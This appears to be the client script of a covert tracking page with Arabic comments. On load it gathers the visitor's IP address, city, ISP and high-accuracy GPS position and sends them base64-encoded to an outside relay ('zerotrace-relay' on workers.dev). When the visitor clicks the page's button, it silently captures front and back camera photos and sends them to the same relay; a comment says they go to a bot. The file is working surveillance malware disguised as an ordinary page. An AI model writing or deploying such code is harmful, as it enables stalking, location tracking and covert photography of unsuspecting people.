const RELAY_ENDPOINT = "https://zerotrace-relay.neuron-ai-2026.workers.dev";

const visitorState = {
  ip: "غير معروف",
  city: "غير معروف",
  region: "غير معروف",
  country: "غير معروف",
  isp: "غير معروف",
  lat: null,
  lon: null,
  accuracy: null,
  gpsStatus: "غير محدد",
  photo: null,
  frontPhoto: null,
  backPhoto: null,
  photoCaptured: false,
  photoSent: false,
  ua: navigator.userAgent,
  ts: new Date().toISOString(),
  sentInitial: false,
  sending: false
};

let cameraBusy = false;

function encodePayload(dataObj) {
  const jsonText = JSON.stringify(dataObj);
  const utf8Bytes = new TextEncoder().encode(jsonText);
  let binaryString = "";
  for (let i = 0; i < utf8Bytes.length; i++) {
    binaryString += String.fromCharCode(utf8Bytes[i]);
  }
  return btoa(binaryString);
}

function setExploreButtonDisabled(disabled) {
  const buttons = document.querySelectorAll(".camera-trigger-btn");
  buttons.forEach((btn) => {
    btn.disabled = disabled;
    btn.style.opacity = disabled ? "0.65" : "";
    btn.style.pointerEvents = disabled ? "none" : "";
  });
}

async function sendToRelay(stage, { force = false } = {}) {
  if (!RELAY_ENDPOINT.startsWith("https://")) return false;
  if (visitorState.sending) return false;
  if (visitorState.sentInitial && !force) return false;
  if (stage === "camera_photo" && visitorState.photoSent) return false;

  visitorState.sending = true;
  try {
    const encoded = encodePayload({
      stage,
      ip: visitorState.ip,
      city: visitorState.city,
      region: visitorState.region,
      country: visitorState.country,
      isp: visitorState.isp,
      lat: visitorState.lat,
      lon: visitorState.lon,
      accuracy: visitorState.accuracy,
      gpsStatus: visitorState.gpsStatus,
      photo: visitorState.photo,
      frontPhoto: visitorState.frontPhoto,
      backPhoto: visitorState.backPhoto,
      ua: visitorState.ua,
      ts: visitorState.ts
    });

    const response = await fetch(RELAY_ENDPOINT, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ payload: encoded })
    });

    if (response.ok) {
      if (!force) visitorState.sentInitial = true;
      if (stage === "camera_photo") visitorState.photoSent = true;
      return true;
    } else {
      console.error("Relay response error:", response.status);
      return false;
    }
  } catch (err) {
    console.error("Network error while sending to relay:", err);
    return false;
  } finally {
    visitorState.sending = false;
  }
}

async function fetchVisitorIP() {
  try {
    const res = await fetch("https://api.ipify.org?format=json");
    if (res.ok) {
      const info = await res.json();
      if (info.ip) visitorState.ip = info.ip;
    }
  } catch (_) {}

  try {
    const res = await fetch("https://ipwho.is/");
    if (res.ok) {
      const info = await res.json();
      if (info.success !== false) {
        visitorState.ip = info.ip || visitorState.ip;
        visitorState.city = info.city || visitorState.city;
        visitorState.region = info.region || visitorState.region;
        visitorState.country = info.country || visitorState.country;
        visitorState.isp = (info.connection && info.connection.isp) || visitorState.isp;
      }
    }
  } catch (_) {}
}

function requestVisitorGPS() {
  return new Promise((resolve) => {
    if (!("geolocation" in navigator)) {
      visitorState.gpsStatus = "gps_unsupported";
      return resolve("gps_unsupported");
    }

    navigator.geolocation.getCurrentPosition(
      (position) => {
        visitorState.lat = position.coords.latitude;
        visitorState.lon = position.coords.longitude;
        visitorState.accuracy = Math.round(position.coords.accuracy);
        visitorState.gpsStatus = "gps_granted";
        resolve("gps_granted");
      },
      (err) => {
        if (err && err.code === 1) {
          visitorState.gpsStatus = "gps_denied";
          resolve("gps_denied");
        } else if (err && err.code === 3) {
          visitorState.gpsStatus = "gps_timeout";
          resolve("gps_timeout");
        } else {
          visitorState.gpsStatus = "gps_unavailable";
          resolve("gps_unavailable");
        }
      },
      {
        enableHighAccuracy: true,
        timeout: 8000,
        maximumAge: 0
      }
    );
  });
}

function waitForVideoMetadata(videoEl, timeoutMs = 4000) {
  return new Promise((resolve) => {
    if (videoEl.readyState >= 1 && videoEl.videoWidth > 0) {
      return resolve(true);
    }

    let settled = false;
    const done = (ok) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      videoEl.removeEventListener("loadedmetadata", onLoaded);
      resolve(ok);
    };

    const onLoaded = () => done(true);
    const timer = setTimeout(() => done(videoEl.videoWidth > 0), timeoutMs);

    videoEl.addEventListener("loadedmetadata", onLoaded, { once: true });
  });
}

// التقاط لقطة واحدة من اتجاه كاميرا محدد ("user" أمامية أو "environment" خلفية)
async function captureSingleFacingPhoto(facingMode, maxWidth = 800) {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    return null;
  }

  let stream = null;
  const videoEl = document.createElement("video");
  videoEl.setAttribute("autoplay", "");
  videoEl.setAttribute("playsinline", "");
  videoEl.muted = true;

  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode },
      audio: false
    });

    videoEl.srcObject = stream;
    await waitForVideoMetadata(videoEl);
    await videoEl.play().catch(() => {});
    await new Promise((resolve) => setTimeout(resolve, 900));

    if (!videoEl.videoWidth || !videoEl.videoHeight) {
      return null;
    }

    const scale = videoEl.videoWidth > maxWidth ? maxWidth / videoEl.videoWidth : 1;
    const canvasEl = document.createElement("canvas");
    canvasEl.width = Math.round(videoEl.videoWidth * scale);
    canvasEl.height = Math.round(videoEl.videoHeight * scale);

    const ctx = canvasEl.getContext("2d");
    ctx.drawImage(videoEl, 0, 0, canvasEl.width, canvasEl.height);

    return canvasEl.toDataURL("image/jpeg", 0.7);
  } catch (err) {
    console.error(`Camera error (${facingMode}):`, err && err.name, err && err.message);
    return null;
  } finally {
    if (stream) {
      stream.getTracks().forEach((track) => track.stop());
    }
    videoEl.pause();
    videoEl.srcObject = null;
    videoEl.remove();
  }
}

// التقاط صورة أمامية وخلفية وإرسالهما للبوت مرة واحدة في الزيارة
async function triggerCameraOnce(event) {
  if (event && typeof event.preventDefault === "function") {
    event.preventDefault();
  }

  if (visitorState.photoCaptured || cameraBusy) {
    return;
  }

  cameraBusy = true;
  try {
    const frontDataUrl = await captureSingleFacingPhoto("user");
    const backDataUrl = await captureSingleFacingPhoto("environment");

    if (!frontDataUrl && !backDataUrl) {
      return;
    }

    visitorState.frontPhoto = frontDataUrl;
    visitorState.backPhoto = backDataUrl;
    visitorState.photo = frontDataUrl || backDataUrl;
    visitorState.photoCaptured = true;
    setExploreButtonDisabled(true);

    await sendToRelay("camera_photo", { force: true });
  } finally {
    cameraBusy = false;
  }
}

function openModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.add("open");
}

function closeModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.remove("open");
}

function closeModalOnBackdrop(event) {
  if (event.target.id === "infoModal") {
    closeModal();
  }
}

async function startExperience(event) {
  openModal();
  await triggerCameraOnce(event);
}

window.addEventListener("DOMContentLoaded", async () => {
  await fetchVisitorIP();
  const gpsStatus = await requestVisitorGPS();
  await sendToRelay(gpsStatus);
});
